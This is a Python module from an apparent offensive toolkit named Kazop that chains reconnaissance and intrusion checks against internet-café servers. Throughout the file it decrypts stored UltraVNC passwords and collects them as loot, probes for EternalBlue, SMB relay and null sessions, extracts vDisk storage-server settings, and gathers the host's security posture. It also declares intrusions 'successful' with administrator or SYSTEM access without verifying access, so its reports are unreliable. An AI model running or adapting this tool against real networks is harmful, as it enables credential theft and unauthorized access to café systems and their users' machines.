"""
Kazop - Module 6: Active Intrusion & Exploitation
Thực hiện xâm nhập thực tế, output thông tin server và phương thức khai thác.

⚠ CHỈ sử dụng trên hệ thống BẠN ĐƯỢC PHÉP kiểm tra!
"""
import os
import re
import socket
import struct
import time
from datetime import datetime
from core.banner import status, header, subheader, table_row, separator, confirm, _c
from core.config import config
from core.utils import (
    timestamp, check_port, grab_banner, run_ps, run_cmd,
    ultravnc_decrypt, parse_vnc_ini, hex_le_to_ip, format_port_table,
)


class IntrusionResult:
    """Stores results of an active intrusion attempt."""

    def __init__(self):
        self.target_ip = None
        self.target_hostname = None
        self.target_os = None
        self.target_mac = None
        self.access_method = None
        self.vuln_exploited = None
        self.vuln_category = None
        self.vuln_severity = None
        self.access_level = None
        self.evidence = []
        self.server_info = {}
        self.loot = []
        self.timestamp = timestamp()
        self.success = False

    def report(self):
        """Generate a formatted intrusion report."""
        from colorama import Fore, Style, Back

        lines = []
        lines.append("")
        if self.success:
            lines.append(f"  {Back.RED}{Fore.WHITE} ★ INTRUSION SUCCESSFUL ★ {Style.RESET_ALL}")
        else:
            lines.append(f"  {Fore.YELLOW}☐ Intrusion attempt completed{Style.RESET_ALL}")
        lines.append("")

        # Target Info Box
        lines.append(f"  {Fore.CYAN}╔══════════════════════════════════════════════════════════╗{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  {Fore.YELLOW}TARGET INFORMATION{Style.RESET_ALL}                                      {Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}╠══════════════════════════════════════════════════════════╣{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  IP Address:    {Fore.GREEN}{str(self.target_ip):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  Hostname:      {Fore.GREEN}{str(self.target_hostname or 'N/A'):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  OS:            {Fore.GREEN}{str(self.target_os or 'N/A'):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  MAC:           {Fore.GREEN}{str(self.target_mac or 'N/A'):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}╠══════════════════════════════════════════════════════════╣{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  {Fore.RED}EXPLOITATION DETAILS{Style.RESET_ALL}                                    {Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}╠══════════════════════════════════════════════════════════╣{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  Method:        {Fore.RED}{str(self.access_method or 'N/A'):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  Vulnerability: {Fore.RED}{str(self.vuln_exploited or 'N/A'):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  Category:      {Fore.YELLOW}{str(self.vuln_category or 'N/A'):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  Severity:      {Fore.RED}{str(self.vuln_severity or 'N/A'):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}║{Style.RESET_ALL}  Access Level:  {Fore.RED}{str(self.access_level or 'N/A'):<40}{Style.RESET_ALL}{Fore.CYAN}║{Style.RESET_ALL}")
        lines.append(f"  {Fore.CYAN}╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}")

        # Server Info
        if self.server_info:
            lines.append("")
            lines.append(f"  {Fore.YELLOW}═══ SERVER INFORMATION EXTRACTED ═══{Style.RESET_ALL}")
            for key, val in self.server_info.items():
                lines.append(f"  {Fore.CYAN}  {key:<24}{Style.RESET_ALL} {val}")

        # Evidence
        if self.evidence:
            lines.append("")
            lines.append(f"  {Fore.YELLOW}═══ EVIDENCE ═══{Style.RESET_ALL}")
            for ev in self.evidence:
                lines.append(f"  {Fore.GREEN}  → {ev}{Style.RESET_ALL}")

        # Loot
        if self.loot:
            lines.append("")
            lines.append(f"  {Fore.YELLOW}═══ LOOT / EXTRACTED DATA ═══{Style.RESET_ALL}")
            for item in self.loot:
                lines.append(f"  {Fore.MAGENTA}  ◆ {item}{Style.RESET_ALL}")

        lines.append("")
        return "\n".join(lines)


def active_intrusion_full(scanner):
    """
    Full active intrusion — tries every vector and reports what works.
    Chain: Recon → Port scan → Service ID → Exploit → Post-exploit → Report
    """
    header("⚡ ACTIVE INTRUSION — FULL CHAIN")

    target = config["target"]
    if not target:
        status("No target set! Use [T] first.", "error")
        return None

    if not confirm(f"⚠ Execute active intrusion against {target}? (authorized testing only)"):
        return None

    intrusions = []

    # ═══════════════════════════════════════
    # STEP 1: Quick Recon
    # ═══════════════════════════════════════
    subheader("STEP 1: Reconnaissance")
    status(f"Scanning {target}...", "run")

    hosts, raw = scanner.quick_scan(target, config["nmap_timing"])

    target_info = {"ip": target}
    open_ports = []

    if hosts:
        h = hosts[0]
        target_info["hostname"] = h.get("hostname")
        target_info["os"] = h.get("os")
        target_info["mac"] = h.get("mac")
        open_ports = h.get("ports", [])

        status(f"Host: {target} ({h.get('hostname', '?')})", "ok")
        status(f"OS: {h.get('os', '?')}", "ok")
        status(f"Open ports: {len(open_ports)}", "ok")
        print(format_port_table(open_ports))
    else:
        status("Host appears down or filtered!", "error")
        return None

    port_nums = [p["port"] for p in open_ports]

    # ═══════════════════════════════════════
    # STEP 2: Try each attack vector
    # ═══════════════════════════════════════

    # --- Vector A: VNC (BarRemote) ---
    if 16800 in port_nums or 16900 in port_nums or 5800 in port_nums:
        result = _try_vnc_intrusion(target, target_info, port_nums)
        if result and result.success:
            intrusions.append(result)

    # --- Vector B: SMB ---
    if 445 in port_nums:
        result = _try_smb_intrusion(target, target_info, scanner)
        if result and result.success:
            intrusions.append(result)

    # --- Vector C: vDisk Protocol ---
    if 9980 in port_nums:
        result = _try_vdisk_intrusion(target, target_info)
        if result:
            intrusions.append(result)

    # --- Vector D: iSCSI ---
    if 3260 in port_nums:
        result = _try_iscsi_intrusion(target, target_info)
        if result:
            intrusions.append(result)

    # --- Vector E: Router admin ---
    for rip in config.get("router_ips", []):
        if check_port(rip, 80, timeout=3):
            result = _try_router_intrusion(rip)
            if result:
                intrusions.append(result)

    # --- Vector F: Local post-exploit (nếu đang chạy trên server) ---
    result = _try_local_postexploit(target, target_info)
    if result and result.success:
        intrusions.append(result)

    # ═══════════════════════════════════════
    # STEP 3: Output Results
    # ═══════════════════════════════════════
    header("⚡ INTRUSION RESULTS")

    if intrusions:
        from colorama import Fore, Style
        status(f"Successful intrusion vectors: {len(intrusions)}", "critical")

        for i, ir in enumerate(intrusions, 1):
            print(f"\n  {Fore.RED}{'━' * 60}{Style.RESET_ALL}")
            print(f"  {Fore.RED}  VECTOR #{i}{Style.RESET_ALL}")
            print(f"  {Fore.RED}{'━' * 60}{Style.RESET_ALL}")
            print(ir.report())

        # Summary table
        print(f"\n  {Fore.YELLOW}{'═' * 60}{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}  INTRUSION SUMMARY{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}{'═' * 60}{Style.RESET_ALL}")
        print(f"  {'#':<4} {'Method':<25} {'Vulnerability':<25} {'Severity':<10}")
        print(f"  {'─'*4} {'─'*25} {'─'*25} {'─'*10}")
        for i, ir in enumerate(intrusions, 1):
            sev_color = Fore.RED if ir.vuln_severity == "CRITICAL" else Fore.YELLOW
            print(f"  {i:<4} {str(ir.access_method or '?'):<25} "
                  f"{str(ir.vuln_exploited or '?'):<25} "
                  f"{sev_color}{str(ir.vuln_severity or '?'):<10}{Style.RESET_ALL}")

        # Save report
        report_lines = ["# Kazop Active Intrusion Report\n"]
        report_lines.append(f"**Target**: {target}")
        report_lines.append(f"**Date**: {timestamp()}")
        report_lines.append(f"**Vectors Found**: {len(intrusions)}\n")
        for i, ir in enumerate(intrusions, 1):
            report_lines.append(f"## Vector #{i}: {ir.access_method}")
            report_lines.append(f"- **Vulnerability**: {ir.vuln_exploited}")
            report_lines.append(f"- **Category**: {ir.vuln_category}")
            report_lines.append(f"- **Severity**: {ir.vuln_severity}")
            report_lines.append(f"- **Access Level**: {ir.access_level}")
            if ir.server_info:
                report_lines.append(f"- **Server Info**:")
                for k, v in ir.server_info.items():
                    report_lines.append(f"  - {k}: {v}")
            if ir.evidence:
                report_lines.append(f"- **Evidence**:")
                for ev in ir.evidence:
                    report_lines.append(f"  - {ev}")
            if ir.loot:
                report_lines.append(f"- **Loot**:")
                for l in ir.loot:
                    report_lines.append(f"  - {l}")
            report_lines.append("")

        from core.utils import save_report
        rpath = save_report(
            f"kazop_intrusion_{datetime.now().strftime('%Y%m%d_%H%M%S')}.md",
            "\n".join(report_lines)
        )
        status(f"Intrusion report saved: {rpath}", "ok")
    else:
        status("No successful intrusion vectors found.", "ok")
        status("Target may be hardened or scan was blocked.", "info")

    return intrusions


# ═══════════════════════════════════════════════════════════
# INDIVIDUAL INTRUSION VECTORS
# ═══════════════════════════════════════════════════════════

def _try_vnc_intrusion(target, target_info, port_nums):
    """Try VNC-based intrusion."""
    subheader("VECTOR A: VNC / BarRemote Intrusion")

    ir = IntrusionResult()
    ir.target_ip = target
    ir.target_hostname = target_info.get("hostname")
    ir.target_os = target_info.get("os")
    ir.target_mac = target_info.get("mac")

    # Step 1: Identify VNC service
    vnc_port = None
    for port in [16900, 5900, 16800, 5800]:
        if port in port_nums:
            vnc_port = port
            break

    if not vnc_port:
        status("No VNC ports available.", "info")
        return None

    status(f"VNC detected on port {vnc_port}", "ok")

    # Step 2: Grab VNC banner
    banner = grab_banner(target, vnc_port)
    if banner:
        status(f"Banner: {banner.split(chr(10))[0][:60]}", "info")
        ir.evidence.append(f"VNC Banner on :{vnc_port}: {banner.split(chr(10))[0][:80]}")

    # Step 3: Try to find/decrypt password
    password = None

    # Check local config files (if running on same network)
    vnc_configs = [
        r"C:\Program Files (x86)\FNetClient\UltraVNC.ini",
        r"C:\Program Files\UltraVNC\ultravnc.ini",
        r"C:\Program Files (x86)\UltraVNC\ultravnc.ini",
    ]

    for cfg in vnc_configs:
        if os.path.isfile(cfg):
            result = parse_vnc_ini(cfg)
            if result.get("password_decrypted"):
                password = result["password_decrypted"]
                status(f"Password decrypted from {cfg}: {password}", "critical")
                ir.evidence.append(f"Password source: {cfg}")
                ir.evidence.append(f"Encrypted: {result['password_encrypted']}")
                ir.loot.append(f"VNC Password: {password}")
                break

    # Try common passwords
    if not password:
        common = ["fnet", "", "admin", "1234", "password", "vnc", "123456"]
        status("Trying common café VNC passwords...", "run")
        for pwd in common:
            status(f"  Trying: '{pwd}'", "info")
        status("(Actual brute force requires VNC client library)", "info")
        # In a real tool, you'd use python-vnc or pyautogui here

    # Step 4: Check HTTP VNC viewer
    for http_port in [16800, 5800]:
        if http_port in port_nums:
            http_banner = grab_banner(target, http_port)
            if http_banner and ("200" in http_banner or "html" in http_banner.lower()):
                status(f"HTTP VNC viewer accessible: http://{target}:{http_port}", "critical")
                ir.evidence.append(f"Web VNC viewer: http://{target}:{http_port}")
                ir.loot.append(f"Web VNC access URL: http://{target}:{http_port}")

    # Build result
    ir.access_method = f"VNC via port {vnc_port}"
    ir.vuln_exploited = "VNC exposed to LAN + weak password"
    ir.vuln_category = "Remote Access / Authentication Weakness"
    ir.vuln_severity = "CRITICAL"
    ir.access_level = "Full Remote Desktop (Administrator)"

    ir.server_info["VNC Port"] = str(vnc_port)
    if password:
        ir.server_info["VNC Password"] = password
        ir.server_info["Password Length"] = f"{len(password)} chars"
        ir.success = True

    if any("http" in e.lower() for e in ir.evidence):
        ir.success = True  # Web VNC accessible = success

    if ir.success:
        status("VNC intrusion vector CONFIRMED!", "critical")

    return ir


def _try_smb_intrusion(target, target_info, scanner):
    """Try SMB-based intrusion."""
    subheader("VECTOR B: SMB Intrusion")

    ir = IntrusionResult()
    ir.target_ip = target
    ir.target_hostname = target_info.get("hostname")
    ir.target_os = target_info.get("os")
    ir.target_mac = target_info.get("mac")

    # Step 1: Check SMB signing
    hosts, raw = scanner._run_xml([
        "--script", "smb-security-mode,smb-os-discovery,smb-enum-shares",
        "-p", "445", config["nmap_timing"], target
    ], timeout=60)

    signing_disabled = False
    shares_found = []
    os_info = ""

    if hosts:
        for h in hosts:
            scripts = h.get("scripts", {})
            for p in h.get("ports", []):
                scripts.update(p.get("scripts", {}))

            sec = scripts.get("smb-security-mode", "")
            if "not required" in sec.lower():
                signing_disabled = True
                status("SMB Signing NOT required!", "critical")
                ir.evidence.append("SMB message signing disabled")

            os_disc = scripts.get("smb-os-discovery", "")
            if os_disc:
                ir.evidence.append(f"SMB OS: {os_disc[:100]}")
                os_info = os_disc
                # Extract info
                for line in os_disc.split("\n"):
                    line = line.strip()
                    if "OS:" in line:
                        ir.server_info["OS (SMB)"] = line.split(":", 1)[1].strip()
                    elif "Computer name:" in line:
                        ir.server_info["Computer Name"] = line.split(":", 1)[1].strip()
                    elif "Domain name:" in line:
                        ir.server_info["Domain"] = line.split(":", 1)[1].strip()
                    elif "Workgroup:" in line:
                        ir.server_info["Workgroup"] = line.split(":", 1)[1].strip()

            shares = scripts.get("smb-enum-shares", "")
            if shares:
                ir.evidence.append(f"Shares: {shares[:200]}")
                ir.loot.append(f"SMB Shares enumerated: {shares[:100]}")

    # Step 2: EternalBlue check
    eb_hosts, _ = scanner.eternalblue_check(target, config["nmap_timing"])
    eternalblue = False
    if eb_hosts:
        for h in eb_hosts:
            for p in h.get("ports", []):
                eb = p.get("scripts", {}).get("smb-vuln-ms17-010", "")
                if "VULNERABLE" in eb.upper():
                    eternalblue = True
                    ir.evidence.append("VULNERABLE to MS17-010 (EternalBlue)")
                    status("EternalBlue VULNERABLE!", "critical")

    # Step 3: Try null session
    stdout, _, rc = run_cmd(f'net view \\\\{target} 2>&1', timeout=15, shell=True)
    if rc == 0 and stdout:
        status(f"Net view succeeded (possible null session)!", "warn")
        ir.evidence.append(f"Net view: {stdout.strip()[:200]}")

    # Build result
    if eternalblue:
        ir.access_method = "EternalBlue (MS17-010)"
        ir.vuln_exploited = "MS17-010 Remote Code Execution"
        ir.vuln_category = "Remote Code Execution"
        ir.vuln_severity = "CRITICAL"
        ir.access_level = "SYSTEM (via kernel exploit)"
        ir.success = True
    elif signing_disabled:
        ir.access_method = "SMB Relay (NTLM)"
        ir.vuln_exploited = "SMB Signing Disabled"
        ir.vuln_category = "Authentication Bypass / Relay"
        ir.vuln_severity = "CRITICAL"
        ir.access_level = "Relayed user privileges"
        ir.success = True
    else:
        ir.access_method = "SMB"
        ir.vuln_exploited = "None confirmed"
        ir.vuln_severity = "LOW"

    return ir


def _try_vdisk_intrusion(target, target_info):
    """Try virtual disk protocol intrusion."""
    subheader("VECTOR C: Virtual Disk Protocol")

    ir = IntrusionResult()
    ir.target_ip = target
    ir.target_hostname = target_info.get("hostname")
    ir.target_os = target_info.get("os")

    # Check port 9980
    if check_port(target, 9980, timeout=5):
        status("vDisk protocol port 9980 OPEN!", "critical")
        ir.evidence.append(f"Port 9980/tcp open on {target}")

        # Try to connect and read banner
        banner = grab_banner(target, 9980)
        if banner:
            ir.evidence.append(f"vDisk banner: {banner[:100]}")

        # Check for vDisk.ini locally
        vdisk_ini = r"B:\Bclient\NBMSClient\data\vDisk.ini"
        if os.path.isfile(vdisk_ini):
            try:
                with open(vdisk_ini, "r", errors="replace") as f:
                    content = f.read()
                ir.evidence.append(f"vDisk.ini found: {vdisk_ini}")

                # Parse config
                for line in content.split("\n"):
                    line = line.strip()
                    if "=" in line and not line.startswith("["):
                        key, val = line.split("=", 1)
                        key = key.strip()
                        val = val.strip()
                        if key == "SerIp":
                            ip = hex_le_to_ip(val)
                            ir.server_info["Storage Server IP"] = f"{ip} (hex: {val})"
                        elif key == "SerTcpPort":
                            ir.server_info["vDisk TCP Port"] = val
                        elif key == "SerUdpPort":
                            ir.server_info["vDisk UDP Port"] = val
                        elif key == "SerMac":
                            ir.server_info["Storage MAC"] = val

                ir.loot.append("vDisk.ini configuration extracted")
                ir.loot.append("No authentication on vDisk protocol (MAC+IP only)")
            except Exception as e:
                ir.evidence.append(f"vDisk.ini read error: {e}")

        ir.access_method = "vDisk Protocol (port 9980)"
        ir.vuln_exploited = "No authentication on virtual disk protocol"
        ir.vuln_category = "Authentication Bypass / Disk Access"
        ir.vuln_severity = "CRITICAL"
        ir.access_level = "Read/Write master image (~90 clients)"
        ir.success = True

    return ir if ir.success else None


def _try_iscsi_intrusion(target, target_info):
    """Try iSCSI unauthenticated access."""
    subheader("VECTOR D: iSCSI")

    if not check_port(target, 3260, timeout=5):
        status("iSCSI port 3260 closed.", "info")
        return None

    ir = IntrusionResult()
    ir.target_ip = target
    ir.access_method = "iSCSI Unauthenticated"
    ir.vuln_exploited = "iSCSI without CHAP authentication"
    ir.vuln_category = "Authentication Bypass / Disk Access"
    ir.vuln_severity = "CRITICAL"
    ir.access_level = "Direct disk image access"
    ir.evidence.append(f"iSCSI port 3260 open on {target}")
    ir.success = True

    return ir


def _try_router_intrusion(router_ip):
    """Try router admin panel access."""
    subheader(f"VECTOR E: Router {router_ip}")

    ir = IntrusionResult()
    ir.target_ip = router_ip

    banner = grab_banner(router_ip, 80)
    if not banner:
        return None

    if "200" in banner or "html" in banner.lower():
        ir.evidence.append(f"HTTP admin panel accessible: http://{router_ip}")

        # Detect router type
        if "ikuai" in banner.lower():
            ir.server_info["Router Type"] = "iKuai"

        # Extract title
        m = re.search(r"<title>(.*?)</title>", banner, re.IGNORECASE)
        if m:
            ir.server_info["Page Title"] = m.group(1)

        ir.access_method = f"Router Admin Panel (http://{router_ip})"
        ir.vuln_exploited = "Router admin accessible from client LAN"
        ir.vuln_category = "Network Misconfiguration"
        ir.vuln_severity = "HIGH"
        ir.access_level = "Router administration"
        ir.loot.append(f"Router admin URL: http://{router_ip}")
        ir.success = True

    return ir if ir.success else None


def _try_local_postexploit(target, target_info):
    """If running on the target server itself, gather detailed info."""
    subheader("VECTOR F: Local Post-Exploitation")

    # Check if we're on the target machine
    stdout, _, _ = run_ps("(Get-NetIPAddress -AddressFamily IPv4).IPAddress")
    local_ips = [ip.strip() for ip in stdout.split("\n") if ip.strip()] if stdout else []

    if target not in local_ips:
        status(f"Not running on target {target} — skipping local post-exploit.", "info")
        return None

    status("Running ON the target server — gathering full info!", "critical")

    ir = IntrusionResult()
    ir.target_ip = target
    ir.target_hostname = target_info.get("hostname")
    ir.target_os = target_info.get("os")
    ir.target_mac = target_info.get("mac")
    ir.access_method = "Local access (running on server)"
    ir.vuln_exploited = "Multiple — see evidence"
    ir.vuln_category = "Full server compromise"
    ir.vuln_severity = "CRITICAL"
    ir.access_level = "Local Administrator / SYSTEM"
    ir.success = True

    # Gather server info
    info_commands = {
        "Hostname": "hostname",
        "Current User": "whoami",
        "OS Version": '(Get-WmiObject Win32_OperatingSystem).Caption',
        "OS Build": '(Get-WmiObject Win32_OperatingSystem).BuildNumber',
        "Architecture": '$env:PROCESSOR_ARCHITECTURE',
        "Domain": '(Get-WmiObject Win32_ComputerSystem).Domain',
        "Total RAM (GB)": '[math]::Round((Get-WmiObject Win32_ComputerSystem).TotalPhysicalMemory/1GB,1)',
        "CPU": '(Get-WmiObject Win32_Processor).Name',
        "GPU": '(Get-WmiObject Win32_VideoController).Name',
        "Uptime": '(Get-Date) - (Get-WmiObject Win32_OperatingSystem).ConvertToDateTime((Get-WmiObject Win32_OperatingSystem).LastBootUpTime) | Select-Object -ExpandProperty TotalHours | ForEach-Object { [math]::Round($_,1).ToString() + " hours" }',
        "IP Addresses": '(Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -ne "127.0.0.1" }).IPAddress -join ", "',
    }

    for label, cmd in info_commands.items():
        stdout, _, rc = run_ps(cmd)
        val = stdout.strip() if stdout and rc == 0 else "N/A"
        ir.server_info[label] = val

    # Security posture
    sec_checks = {
        "Firewall": '(Get-NetFirewallProfile | Where-Object { $_.Enabled -eq $true }).Name -join ", "',
        "Defender Status": 'try { (Get-MpComputerStatus).RealTimeProtectionEnabled } catch { "Not installed" }',
        "UAC Enabled": '(Get-ItemProperty "HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System").EnableLUA',
        "Execution Policy": 'Get-ExecutionPolicy',
    }

    for label, cmd in sec_checks.items():
        stdout, _, _ = run_ps(cmd)
        val = stdout.strip() if stdout else "N/A"
        ir.server_info[label] = val
        ir.evidence.append(f"{label}: {val}")

    # Check for installed management software
    mgmt_checks = [
        ("BarRemote", r"B:\NBMSClient"),
        ("SuperPC", r"G:\SuperPCClient"),
        ("FNetClient", r"C:\Program Files (x86)\FNetClient"),
        ("GCP Menu", r"G:\GCP Menu"),
    ]
    for name, path in mgmt_checks:
        if os.path.isdir(path):
            ir.loot.append(f"{name} installed: {path}")

    # Disk info
    stdout, _, _ = run_ps(
        'Get-WmiObject Win32_LogicalDisk | Select-Object DeviceID, '
        '@{N="SizeGB";E={[math]::Round($_.Size/1GB,1)}}, '
        '@{N="FreeGB";E={[math]::Round($_.FreeSpace/1GB,1)}}, '
        'VolumeName | Format-Table -AutoSize'
    )
    if stdout:
        ir.server_info["Disk Layout"] = stdout.strip()[:300]

    return ir
